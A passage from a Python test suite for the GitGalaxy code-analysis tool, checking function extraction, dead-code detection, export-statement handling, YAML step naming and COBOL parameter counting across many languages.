    extending backwards over the declaration rather than sliding a line earlier.
    Mode D can do that safely only because it computes `sat_end_line`
    independently, unlike the brace/label modes' `start_line + loc - 1`.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    shell = StructuralExtractor("shell", LANGUAGE_DEFINITIONS)
    code = 'f_create_role()\n{\n    : "$1"\n}\n\nf_inline() {\n    : "$1"\n}\n'
    by_name = {f["name"]: f for f in shell.splice(code, "").get("functions", [])}

    kr = by_name["f_create_role"]
    assert kr["start_line"] == 1, "the K&R declaration is on line 1, not the brace on line 2"
    assert kr["end_line"] == 4, "the end must not move with the start -- the span extends, not slides"
    assert kr["loc"] == 3, "the satellite's own text is untouched; only the anchor moved"

    same_line = by_name["f_inline"]
    assert same_line["start_line"] == 6, "the same-line brace form was already correct and must not move"
    assert same_line["end_line"] == 8
    assert same_line["loc"] == 3


def test_mode_d_anchor_does_not_move_when_the_name_is_on_the_opener():
    """#2758's guard: the anchor only follows a name the lookback had to recover
    from an earlier line. When `_extract_semantic_name` finds the name on the
    opener line itself -- the common case in every Mode D language -- nothing
    about the position changes.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    shell = StructuralExtractor("shell", LANGUAGE_DEFINITIONS)
    code = 'function f_named {\n    : "$1"\n}\n'
    funcs = [f for f in shell.splice(code, "").get("functions", []) if f["name"] == "f_named"]
    assert funcs and funcs[0]["start_line"] == 1


# ==============================================================================
# #2777 / #2768 / #2774 / #2767: THE ORPHAN CENSUS, SECOND PASS
# ==============================================================================
def test_orphan_name_match_is_not_anchored_by_word_boundaries():
    """#2777: `\\b` asserts a `\\w`<->`\\W` TRANSITION, not "no adjacent word char".

    For a name that itself ends in a non-word character -- ruby `empty?`,
    `save!`, `name=`, C++ `operator==` -- the trailing `\\b` demanded that the
    NEXT character be a word character, which it never is. The pattern matched
    NOTHING, not even the declaration, so `_is_orphan` saw `inside == 0` and
    `outside == 0`, applied the declaration discount and returned True
    unconditionally: 32 of 32 such ruby functions and 12 of 12 such C++ ones in
    the crucible were reported dead code regardless of use.
    """
    from gitgalaxy.core.detector import _name_boundary_pattern

    # The exact shape that failed: a name ending in a non-word character,
    # followed by a call paren.
    used = re.compile(_name_boundary_pattern("empty?"))
    assert len(used.findall("x.empty?()\ndef empty?\n")) == 2, (
        "a name ending in `?` must match both its call and its declaration"
    )
    assert re.compile(_name_boundary_pattern("operator==")).search("if (a operator==(b))"), (
        "a C++ operator overload name must be matchable"
    )

    # Equivalence for an ordinary all-word name -- no currently-correct language moves.
    for name, hay in (("probe", "probe()"), ("B", "B()"), ("probe_globals", "probe_globals()")):
        assert re.compile(_name_boundary_pattern(name)).findall(hay) == re.compile(
            r"\b" + re.escape(name) + r"\b"
        ).findall(hay), f"{name}: lookarounds must be equivalent to \\b for an all-word name"

    # And the boundary must still BE a boundary -- a prefix is not a match.
    assert not re.compile(_name_boundary_pattern("probe")).search("probe_globals()"), (
        "the lookarounds must not widen the test into a prefix match"
    )


def test_ruby_predicate_method_is_orphaned_only_when_actually_uncalled():
    """#2777, end to end: the population is a whole language idiom, not a fringe."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    ruby = StructuralExtractor("ruby", LANGUAGE_DEFINITIONS)

    called = "def image?\n  true\nend\n\ndef render\n  image?\nend\n"
    orphans = [f["name"] for f in ruby.splice(called, "").get("functions", []) if f.get("usage_status") == 1]
    assert "image?" not in orphans, "a predicate method with a real caller is not an orphan"

    uncalled = "def image?\n  true\nend\n\ndef render\n  true\nend\n"
    orphans = [f["name"] for f in ruby.splice(uncalled, "").get("functions", []) if f.get("usage_status") == 1]
    assert "image?" in orphans, "a predicate method nothing calls still is one"


def test_short_function_names_are_eligible_for_the_orphan_census():
    """#2768: `len(func_name) > 3` meant a function named in three characters or
    fewer could never be reported unused, in any language, under any
    circumstances -- 3.6% of extracted functions corpus-wide, 29.4% of lua's.

    It was a proxy from the pre-#2727 whole-file token-frequency test, where a
    short name was likely to collide with unrelated text. #2754's test is
    span-scoped and boundary-anchored, so it answers a three-character name as
    reliably as a thirty-character one.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    py = StructuralExtractor("python", LANGUAGE_DEFINITIONS)

    code = "def add(a, b):\n    return a + b\n\n\ndef run():\n    return add(1, 2)\n"
    funcs = py.splice(code, "").get("functions", [])
    orphans = [f["name"] for f in funcs if f.get("usage_status") == 1]
    assert "add" in [f["name"] for f in funcs], "sanity: the short function was extracted"
    assert "add" not in orphans, "a short name with a real caller is not an orphan"
    assert "run" in orphans, "a short name nothing calls is an orphan -- it was exempt before #2768"


def test_export_statement_is_a_visibility_declaration_not_a_use():
    """#2774: naming a function in an export statement cleared its orphan flag.

    That is the ONE mention a library is guaranteed to make of a function it
    never calls itself, so the census was blind to exactly the population it is
    asked about: a library whose every function is exported and none called
    internally reported zero dead code. Measured on keyword-rosetta/data/shell,
    3 orphans per file without the `export -f` lines and 0 with them.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    shell = StructuralExtractor("shell", LANGUAGE_DEFINITIONS)

    exported = 'probe_globals() {\n    : "$1"\n}\n\nexport -f probe_globals\n'
    orphans = [f["name"] for f in shell.splice(exported, "").get("functions", []) if f.get("usage_status") == 1]
    assert "probe_globals" in orphans, "an exported, never-called function is dead code, not a use"

    # The negative that rules out the whole-line approach: a GENUINE call must
    # still count even when it shares a line with an export statement.
    called = 'probe_globals() {\n    : "$1"\n}\n\nexport RESULT="$(probe_globals)"\n'
    orphans = [f["name"] for f in shell.splice(called, "").get("functions", []) if f.get("usage_status") == 1]
    assert "probe_globals" not in orphans, (
        "only the exported NAME's own span is discounted -- a real call on an export line still counts"
    )


def test_visibility_export_rules_capture_a_name():
    """#2774: the opt-in contract. A language joins the exemption by declaring a
    `_visibility_export` rule whose group 1 is the exported NAME -- deliberately
    not the `api` rule, whose broad visibility MODIFIERS (javascript's bare
    `export`, java's bare `public`) would swallow genuine calls.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    expected = {
        "shell": ("export -f probe_globals", "probe_globals"),
        "tcl": ("namespace export probe_globals", "probe_globals"),
        "ruby": ("module_function :probe_globals", "probe_globals"),
        "powershell": ("Export-ModuleMember -Function probe_globals", "probe_globals"),
        "assembly": ("global probe_globals", "probe_globals"),
        # #2872: `m4_provide`/`AC_PROVIDE` publish a macro as a provided feature,
        # naming exactly one macro per clause -- the singular form.
        "m4": ("m4_provide([probe_globals])", "probe_globals"),
    }
    declared = {
        lang for lang, cfg in LANGUAGE_DEFINITIONS.items() if cfg.get("rules", {}).get("_visibility_export") is not None
    }
    assert declared == set(expected), f"exactly the six export-by-name languages opt in, got {declared}"

    for lang, (line, name) in expected.items():
        rule = LANGUAGE_DEFINITIONS[lang]["rules"]["_visibility_export"]
        m = rule.search(line)
        assert m is not None, f"{lang}: `{line}` must match its own export idiom"
        assert m.group(1) == name, f"{lang}: group 1 must be the exported NAME, got {m.group(1)!r}"


def test_visibility_export_list_rules_capture_a_region_of_names():
    """#2823: the plural half of the same opt-in contract. A language whose
    export construct names MANY functions at once declares
    `_visibility_export_list` instead, and its capture groups are REGIONS whose
    name tokens `detector.py` discounts one offset at a time.

    Two keys rather than one generalised key, because the singular form records
    a group's own start offset verbatim: assembly exports `.foo` and ruby
    exports `save!`, and a region tokenizer would put those offsets one
    character off (`.foo` -> `foo`) and silently stop discounting them.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    expected = {
        "haskell": ("module A (probeGlobals, probeTest) where", ["probeGlobals", "probeTest"]),
        "scheme": ("(export probe-globals probe-test)", ["probe-globals", "probe-test"]),
        # #2872: a `.PHONY:` prerequisite list names an arbitrary number of
        # targets in one clause -- the list form.
        "makefile": (".PHONY: probe_globals probe_test", ["probe_globals", "probe_test"]),
        # #2502: a PL/I PACKAGE names every exported procedure in one EXPORTS list.
        "pli": ("PROBES: PACKAGE EXPORTS(PROBE_GLOBALS, PROBE_TEST);", ["PROBE_GLOBALS", "PROBE_TEST"]),
        # #2503: an ENTRY statement publishes any number of additional entry
        # points defined elsewhere in the same member -- the list form.
        "hlasm": ("         ENTRY PROBEGLB,PROBETST", ["PROBEGLB", "PROBETST"]),
        # #11125: erlang's `-export` list holds `name/arity` entries.
        "erlang": ("-export([probe_globals/0, probe_test/1]).", ["probe_globals", "probe_test"]),
    }
    declared = {
        lang
        for lang, cfg in LANGUAGE_DEFINITIONS.items()
        if cfg.get("rules", {}).get("_visibility_export_list") is not None
    }
    assert declared == set(expected), f"only these export-a-list languages opt in, got {declared}"

    for lang, (line, names) in expected.items():
        rule = LANGUAGE_DEFINITIONS[lang]["rules"]["_visibility_export_list"]
        m = rule.search(line)
        assert m is not None, f"{lang}: `{line}` must match its own export idiom"
        region = next((g for g in m.groups() if g), None)
        assert region is not None, f"{lang}: some capture group must hold the exported names"
        for name in names:
            assert name in region, f"{lang}: the captured region must hold {name!r}, got {region!r}"


def test_the_two_export_keys_never_disagree_about_a_language():
    """A language declares the singular form or the plural one, not both: the
    two build the same set of discounted offsets, and a language holding both
    would be saying its export statement is simultaneously one name and a list
    of them. Nothing in the engine forbids it -- this is the review gate.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    both = {
        lang
        for lang, cfg in LANGUAGE_DEFINITIONS.items()
        if cfg.get("rules", {}).get("_visibility_export") is not None
        and cfg.get("rules", {}).get("_visibility_export_list") is not None
    }
    assert not both, f"a language declares one export form or the other, not both: {both}"


def test_yaml_steps_take_their_name_from_the_adjacent_name_key():
    """#2767: every extracted yaml step was named `run`, so the orphan census,
    the duplicate census and per-step identity were all dead -- in a scanned
    repo, every CI step in `function_data` was a row called `run`.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    yml = StructuralExtractor("yaml", LANGUAGE_DEFINITIONS)

    workflow = (
        "jobs:\n"
        "  build:\n"
        "    name: My Job\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - name: Install dependencies\n"
        "        run: pip install -e .\n"
        "      - name: Run the test suite\n"
        "        id: tests\n"
        "        env:\n"
        '          CI: "1"\n'
        "        run: pytest tests/\n"
        "      - run: echo unnamed\n"
    )
    names = [f["name"] for f in yml.splice(workflow, "").get("functions", [])]

    # The whole name, not its last word: `words[-1]` truncation would collide
    # "Build the wheel" with "Publish the wheel" and manufacture false duplicates.
    assert "Install dependencies" in names, "a named step takes its whole name"
    assert "Run the test suite" in names, "a bounded step-over reaches past `id:`/`env:` keys"
    assert "run" in names, "an unnamed step still falls back to the keyword"

    # The job-level `name:` belongs to the job, not to any step.
    assert "My Job" not in names, "a job-level name: must not be captured as a step name"


# ==============================================================================
# TEST: #1295'S CSS/HTML CLASS-EXTRACTION SCOPE DECISION IS ENFORCED (#2798)
# ==============================================================================
def test_css_selectors_never_reach_named_class_extraction():
    """
    Regression for #2798 / the #1824 reversal.

    Epic #1295 decided permanently that css and html are out of scope for NAMED
    class extraction: `class_data`'s schema is `class_name`/`inheritance_parents`/
    `method_count`/`state_entanglement`, and a CSS selector has none of those, so
    every row it produced would carry `method_count=0`/`inheritance_parents=[]`
    forever (tests/extraction/how_to_extend_class_start_named_extraction.md,
    "Decided: not extending css or html").

    The decision was written but never enforced in the extractor, and #1824 -- a
    css `class_start` REGEX improvement, five days later -- added "css" to
    `_CLASS_START_NAMED_EXTRACTION_LANGS` without mentioning it, taking css's
    crucible `found_classes` 0 -> 90 in the same commit. Nothing caught that: both
    tools that reconcile class extraction force css/html's class panels to N/A for
    this very decision, so the reversal landed in the one blind spot the decision
    itself created.
    """
    from gitgalaxy.core.detector import (
        _CLASS_EXTRACTION_OUT_OF_SCOPE_LANGS,
        _CLASS_START_NAMED_EXTRACTION_LANGS,
    )
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    assert _CLASS_EXTRACTION_OUT_OF_SCOPE_LANGS == {"css", "html"}
    overlap = _CLASS_EXTRACTION_OUT_OF_SCOPE_LANGS & _CLASS_START_NAMED_EXTRACTION_LANGS
    assert not overlap, (
        f"{sorted(overlap)} is both allowlisted for named class extraction and decided "
        "permanently out of scope for it (#1295) -- exactly how #1824 regressed. Remove it "
        "from one set or re-derive the decision from the how-to doc's own section first"
    )

    css = StructuralExtractor("css", LANGUAGE_DEFINITIONS)
    result = css.splice(".rosetta-risk { x: expression(1); }\n#probe-id { color: red; }\n", "")

    assert result.get("classes") == [], (
        f"css selectors reached class_data: {result.get('classes')} -- #1295 ruled named "
        "class extraction permanently out of scope for css"
    )
    # The numeric signal is deliberately untouched: the decision says so in as many
    # words ("unaffected by this decision and stays exactly as-is for both
    # languages"). It still feeds the risk equations; what it must not do is claim a
    # selector is a named class.
    assert result["equations"].get("class_start") == 2, (
        "the class_start SIGNAL must still count both selectors -- #1295 scoped its decision to named extraction only"
    )


def test_html_tags_never_reach_named_class_extraction():
    """#2798's other half. html's `class_start` matches a curated, risk-relevant TAG
    list (`form`, `table`, `svg`, custom elements) chosen for attack surface, not for
    class-likeness -- so an extracted `<table>` would be as wrong as an extracted
    `.foo`. html was never in the allowlist, so today the legacy generic fallback is
    what happens to return nothing; this pins the intent rather than the accident."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    html = StructuralExtractor("html", LANGUAGE_DEFINITIONS)
    result = html.splice("<form action='/x'>\n<table>\n<tr><td>1</td></tr>\n</table>\n</form>\n", "")

    assert result.get("classes") == [], (
        f"html tags reached class_data: {result.get('classes')} -- #1295 ruled named "
        "class extraction permanently out of scope for html"
    )
    assert result["equations"].get("class_start") == 2, "the class_start SIGNAL must still count the risk-relevant tags"


def test_mode_e_statement_buckets_leave_the_function_population():
    """#2792: `functions_found` sqlite 31 against a 13-function planted program.

    Mode E (`_slice_by_terminator`) never captures a name from source: it cleaves
    on the terminator and labels each bucket after the igniter keyword. The count
    therefore scales with statement volume, not with the program -- and it is the
    denominator of six per-function descriptors. #2547 already agreed these names
    are never real callable identifiers; only the population had not been told.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    def population(lang, code):
        functions = StructuralExtractor(lang, LANGUAGE_DEFINITIONS).splice(code, "")["functions"]
        return [f["name"] for f in functions if not f.get("is_synthetic_slice")]

    assert population("sqlite", "CREATE TABLE t (a INT);\nSELECT * FROM t;\n") == []
    # ...and a language whose func_start captures real identifiers is untouched.
    assert population("python", "def probe_a():\n    return 1\n") == ["probe_a"]


def test_closed_literal_keyword_buckets_stay_in_the_population():
    """#2792 declined #2728's other family, and this is the measurement that
    settled it -- not a decision inherited from #2728's own deferral note.

    Excluding a name from the population drops its row from `function_data`,
    which is what `tests/tools/tree_sitter_accuracy_audit.py` compares against
    the grammar. tree-sitter-css has dedicated nodes for these constructs and
    `docs/language_status/css.md` publishes 25/25 function precision on exactly
    them; excluding them measured `found_functions: 25 -> 0` on the pinned
    crucible. A `@media` block is a real construct GitGalaxy correctly located.
    Whether it should be called a *function* is a cross-language comparison
    question, and keyword-rosetta answers it by reporting the cell incomparable.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    def population(lang, code):
        functions = StructuralExtractor(lang, LANGUAGE_DEFINITIONS).splice(code, "")["functions"]
        return [f["name"] for f in functions if not f.get("is_synthetic_slice")]

    assert population("css", "@media screen { .a { color: red; } }\n") == ["media"]
    assert population("dockerfile", 'FROM debian\nRUN apt-get update\nCMD ["x"]\n') == ["RUN", "CMD"]
    # They are still neither orphans nor duplicates -- #2728 is untouched.
    docker = StructuralExtractor("dockerfile", LANGUAGE_DEFINITIONS)
    eq = docker.splice("FROM debian\nRUN apt-get update\nRUN apt-get update\n", "")["equations"]
    assert not eq.get("duplicate_logic")
    assert not eq.get("unreferenced_by_name")


def test_mode_e_bucket_names_are_only_uncountable_for_a_mode_e_language():
    """#2792's narrowing guard, the same shape as #2691's "Main" guard.

    `_is_synthetic_satellite_name` matches `<KEYWORD>_Statement` for EVERY
    language, which is right for the orphan check -- a false positive there
    costs nothing. In the population a false positive erases a real declaration,
    and `SELECT_Statement` is a legal identifier in a language that does not
    slice on a terminator, so the exclusion is gated on the slicing mode the
    engine actually dispatches on.
    """
    from gitgalaxy.core.detector import ScopeParsingRegistry, _is_synthetic_satellite_name
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    assert _is_synthetic_satellite_name("SELECT_Statement"), (
        "if this becomes False the orphan check and the population test have "
        "converged and this guard no longer guards anything"
    )
    assert ScopeParsingRegistry.get_mode("sqlite") == "mode_e"
    assert ScopeParsingRegistry.get_mode("python") is None

    sqlite = StructuralExtractor("sqlite", LANGUAGE_DEFINITIONS)
    python = StructuralExtractor("python", LANGUAGE_DEFINITIONS)
    assert sqlite._is_uncountable_slice("SELECT_Statement")
    assert not python._is_uncountable_slice("SELECT_Statement")


def test_a_truncated_mode_e_label_is_still_a_mode_e_label():
    """#2792: the truncation suffixes are stripped for the Mode E family and
    deliberately NOT for `_UNCOUNTABLE_SLICE_NAMES`.

    #2691 kept them because `Main_[Truncated]` is a real function that ran off
    the end of the file. `Declarative_Block_[Unterminated]` is the same bucket
    label as `Declarative_Block`; whether the statement was terminated says
    nothing about whether anyone wrote a name. Left unstripped it kept exactly
    one phantom function in the corpus's `sqlite/main.sql`, so the count could
    never reach the honest 0 that lets the cell be reported as incomparable.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    sqlite = StructuralExtractor("sqlite", LANGUAGE_DEFINITIONS)
    assert sqlite._is_uncountable_slice("Declarative_Block_[Unterminated]")
    assert sqlite._is_uncountable_slice("Declarative_Block")

    # The #2691 carve-out survives: a real name that hit EOF is still counted.
    go = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    assert not go._is_uncountable_slice("Main_[Truncated]")
    assert not go._is_uncountable_slice("Main")


def test_synthesizes_all_function_names_is_the_reportable_form_of_the_same_rule():
    """#2792/#2795: keyword-rosetta reads this to mark `functions_found` n/a.

    An honest 0 must be reported as INCOMPARABLE, not scored as a -100% outlier
    against languages that have functions -- otherwise this fix trades a wrong
    number for a bigger red dot. The predicate is exported from the engine so
    the corpus cannot hand-list a set that drifts from what the slicer emits,
    and it must cover exactly the languages whose population this fix empties.
    """
    from gitgalaxy.core.detector import synthesizes_all_function_names
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    for lang in ("markdown", "sqlite"):
        assert synthesizes_all_function_names(lang, LANGUAGE_DEFINITIONS[lang]["rules"])
    # The closed-literal languages keep a population, so they must NOT qualify --
    # a cell marked n/a while the scan reads 17 is a mismatch, not an absence.
    for lang in ("dockerfile", "css", "html", "yaml", "python", "go", "makefile", "m4"):
        assert not synthesizes_all_function_names(lang, LANGUAGE_DEFINITIONS[lang]["rules"])

    # markdown qualifies on rule absence; sqlite must qualify on slicing mode.
    assert StructuralExtractor("sqlite", LANGUAGE_DEFINITIONS)._slices_by_terminator


def test_cobol_paragraph_entry_using_is_inside_the_args_window_2863():
    """
    #2863: a COBOL paragraph declares its parameters in an `ENTRY 'NAME'
    USING <item>` statement on the line AFTER the label -- a paragraph name is
    terminated by its own period, so the declaration is necessarily a separate
    statement. `_mode_a_args_window_end` extends only across a language's
    line-continuation marker and cobol correctly has none (its fixed-format
    continuation is a column-7 indicator on the CONTINUING line), so the
    window used to be exactly the label line and the declaration always fell
    one line outside it. The symptom was a single function record disagreeing
    with itself: `hit_vector["args"] == 1` (the block's own rule tally, which
    sees the clause) while `args == 0` (the bounded per-function count, which
    `avg_func_args` averages).

    `_cobol_args_window_end` now extends the window across leading `ENTRY`
    statements only. This test pins both halves of that -- what must now be
    reached, and what must still be out of reach:

    - `PROBE-GLOBALS` declares one operand and must measure 1.
    - `PROBE-MULTI` declares three (`USING A, B, C`) and must measure 3, which
      is also what proves #2830's `_count_cobol_using_operands` reaches the
      per-function path and not just the file-level count.
    - `PROBE-COMMENTED` has a banner comment between its label and its `ENTRY`.
      `prism` blanks comment lines in place to preserve line numbering, so that
      reaches the window scan as an empty line; blank lines must be transparent
      or the measurement would depend on whether the author commented the
      paragraph.
    - `PROBE-CALLER` must stay at 0. `CALL ... USING` is an INVOCATION -- it
      passes arguments to a subprogram rather than declaring the paragraph's
      own -- and is by far the dominant shape in real COBOL: over the
      language-crucible corpus (570 files, 10155 paragraphs) 123 of the 158
      unattributed `USING`/`RETURNING` clauses are `CALL`, and none of the 158
      is a parameter declaration. Widening this window to the block would
      manufacture wrong per-paragraph counts, which is exactly what the bound
      added by #1973/#2483 exists to prevent.
    - `PROBE-LATE` must stay at 0: only LEADING `ENTRY` statements extend the
      window, so an `ENTRY` that appears after an ordinary statement is not
      swept in.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS
    from gitgalaxy.core.prism import Prism

    source = (
        "       PROBE-GLOBALS.\n"
        "           ENTRY 'PROBE-GLOBALS' USING ARGV-BLOCK.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-MULTI.\n"
        "           ENTRY 'PROBE-MULTI' USING WS-A, WS-B, WS-C.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-COMMENTED.\n"
        "      * banner comment between the label and its ENTRY\n"
        "           ENTRY 'PROBE-COMMENTED' USING ARGV-BLOCK.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-CALLER.\n"
        "           CALL 'CSUTLDTC' USING WS-A, WS-B, WS-C.\n"
        "           DISPLAY REGION-ITEM.\n"
        "       PROBE-LATE.\n"
        "           DISPLAY REGION-ITEM.\n"
        "           ENTRY 'PROBE-LATE' USING ARGV-BLOCK.\n"
    )
    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = prism.split_streams(source, "cobol")["code_stream"]
    result = StructuralExtractor("cobol", LANGUAGE_DEFINITIONS).splice(code, "")

    found = {fn["name"]: fn for fn in result.get("functions", [])}
    for name in ("PROBE-GLOBALS", "PROBE-MULTI", "PROBE-COMMENTED", "PROBE-CALLER", "PROBE-LATE"):
        assert name in found, f"{name} should be extracted as a paragraph, got {sorted(found)}"

    assert found["PROBE-GLOBALS"]["args"] == 1, (
        f"a paragraph's own ENTRY ... USING must be inside its args window, got {found['PROBE-GLOBALS']['args']}"
    )
    assert found["PROBE-MULTI"]["args"] == 3, (
        f"#2830's operand counting must reach the per-function path, got {found['PROBE-MULTI']['args']}"
    )
    assert found["PROBE-COMMENTED"]["args"] == 1, (
        "a blanked comment line between the label and its ENTRY must be transparent, "
        f"got {found['PROBE-COMMENTED']['args']}"
    )
    assert found["PROBE-CALLER"]["args"] == 0, (
        "CALL ... USING is an invocation, not a declaration, and must never be "
        f"counted as the paragraph's own parameters, got {found['PROBE-CALLER']['args']}"
    )
    assert found["PROBE-LATE"]["args"] == 0, (
        f"only LEADING ENTRY statements extend the window, got {found['PROBE-LATE']['args']}"
    )

    # The defect's signature: the block's rule tally saw the clause all along.
    # PROBE-CALLER keeps that disagreement, and it is correct for it to.
    assert found["PROBE-CALLER"]["hit_vector"].get("args", 0) == 1


# ==============================================================================
# #2908 PHASE 2: is_public / is_documented CONTRACT TESTS
# ==============================================================================
# One test per declaration family, run through the real Prism + StructuralExtractor
# (LANGUAGE_DEFINITIONS/LEXICAL_FAMILY_HEURISTICS) rather than MOCK_LANG_DEFS --
# is_public/is_documented read each language's real `api`/`doc`/export rules, so a
# hand-rolled mock rule set would test the harness, not the contract.


def test_detector_is_public_is_documented_preceding_block_c():
    """Family 1: preceding-block (C-like). A `/** ... */` doc comment ending
    2 lines above a header sets is_documented; a unit with nothing nearby, or
    only a comment 6 lines above (outside k=5), does not. A non-static
    column-0 declarator is_public via the api rule (A); `static` is not."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "/** Adds two numbers. */\n"
        "\n"
        "int add(int a, int b) {\n"
        "    return a + b;\n"
        "}\n"
        "\n"
        "static int helper(int x) {\n"
        "    return x;\n"
        "}\n"
        "\n"
        "int no_comment_nearby(void) {\n"
        "    return 0;\n"
        "}\n"
        "\n"
        "/** Far doc comment. */\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "\n"
        "int far_from_doc(void) {\n"
        "    return 0;\n"
        "}\n"
    )
    refraction = prism.split_streams(code, "c")
    positional = prism.split_positional_comment_stream(code, "c")
    result = StructuralExtractor("c", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    # doc comment ending 2 lines above the header -> documented
    assert found["add"]["is_documented"] is True
    # no doc comment anywhere nearby -> not documented
    assert found["no_comment_nearby"]["is_documented"] is False
    # doc comment ending 6 lines above (outside k=5) -> not documented
    assert found["far_from_doc"]["is_documented"] is False

    # non-static column-0 declarator, api-rule-matched -> public
    assert found["add"]["is_public"] is True
    # static -> not api-matched, not export-listed -> not public
    assert found["helper"]["is_public"] is False


def test_detector_is_public_is_documented_docstring_position_python():
    """Family 2: docstring-position (python). A real `\"\"\"...\"\"\"` docstring
    sets is_documented via the D3 fallback (the positional pass can't see a
    docstring -- it's a code_stream string literal, not a comment). A `#`
    comment matching the `doc` rule's `:param` tag, sitting above a decorator
    stack, sets is_documented via the real positional pass -- decorators
    between the comment and `def` stay inside the k=5 window."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "def entry():\n"
        '    """Runs the thing."""\n'
        "    return 1\n"
        "\n"
        "\n"
        "# :param x: something\n"
        "@decorator\n"
        "@another\n"
        "def decorated(x):\n"
        "    return x\n"
    )
    refraction = prism.split_streams(code, "python")
    positional = prism.split_positional_comment_stream(code, "python")
    result = StructuralExtractor("python", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    # real below-header docstring -> documented via the D3 fallback
    assert found["entry"]["is_documented"] is True
    # `:param` comment above a decorator stack, within k=5 -> documented via
    # the real positional pass
    assert found["decorated"]["is_documented"] is True


def test_detector_is_public_is_documented_export_list_makefile():
    """Family 3: export-list. makefile's `.PHONY: foo` is a
    `_visibility_export_list` rule (#2902's re-plant). A target named in it
    is public via B; a target absent from it (and outside the api rule's own
    hardcoded target-name whitelist) is not."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = ".PHONY: foo\n\nfoo:\n\techo foo\n\nbar:\n\techo bar\n"
    refraction = prism.split_streams(code, "makefile")
    positional = prism.split_positional_comment_stream(code, "makefile")
    result = StructuralExtractor("makefile", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    assert found["foo"]["is_public"] is True, "a name in .PHONY's export list must be public"
    assert found["bar"]["is_public"] is False, "a name absent from the export list must not be public"


def test_detector_is_public_is_documented_positional_invocation_cobol():
    """Family 4: positional-invocation (cobol). A `*> @param` structured
    comment immediately before a paragraph label sets is_documented via the
    positional_anchored pass. A paragraph's own `ENTRY "name"` statement --
    real COBOL syntax for a callable entry point -- sets is_public via A,
    matched by name through `_name_boundary_pattern` against the hyphenated
    paragraph name inside its own header window."""
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    code = (
        "       IDENTIFICATION DIVISION.\n"
        "       PROGRAM-ID. TESTPROG.\n"
        "       PROCEDURE DIVISION.\n"
        "      *> @param none\n"
        "       PROBE-GLOBALS.\n"
        '           ENTRY "PROBE-GLOBALS".\n'
        "           DISPLAY 'HI'.\n"
        "           STOP RUN.\n"
        "\n"
        "       OTHER-PARA.\n"
        "           DISPLAY 'BYE'.\n"
    )
    refraction = prism.split_streams(code, "cobol")
    positional = prism.split_positional_comment_stream(code, "cobol")
    result = StructuralExtractor("cobol", LANGUAGE_DEFINITIONS).splice(
        code_stream=refraction["code_stream"],
        comment_stream=refraction["comment_stream"],
        raw_content=code,
        positional_comment_stream=positional,
    )
    found = {fn["name"]: fn for fn in result["functions"]}

    # `*> @param` comment line immediately before the paragraph label -> documented
    assert found["PROBE-GLOBALS"]["is_documented"] is True
    # hyphenated paragraph name matched via _name_boundary_pattern where the
    # api rule (ENTRY) fires inside the paragraph's own header window
    assert found["PROBE-GLOBALS"]["is_public"] is True
    # a paragraph with neither an ENTRY statement nor an export-list mention
    assert found["OTHER-PARA"]["is_public"] is False


# ==============================================================================
# #2908 PHASE 2 FOLLOW-UP: is_documented FOR THE NESTED-COMMENT / PERL / POD
# COMMENT FAMILIES
